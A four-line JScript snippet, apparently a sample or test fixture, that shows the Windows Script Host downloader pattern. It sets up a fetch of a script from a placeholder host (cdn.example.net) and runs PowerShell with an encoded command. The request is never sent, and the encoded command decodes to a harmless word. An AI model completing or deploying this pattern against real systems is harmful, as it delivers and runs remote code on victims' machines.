var s = new ActiveXObject("WScript.Shell");
var h = new ActiveXObject("MSXML2.XMLHTTP");
h.open("GET","http://cdn.example.net/x.js",false);
s.Run("powershell -enc SGVsbG8=");
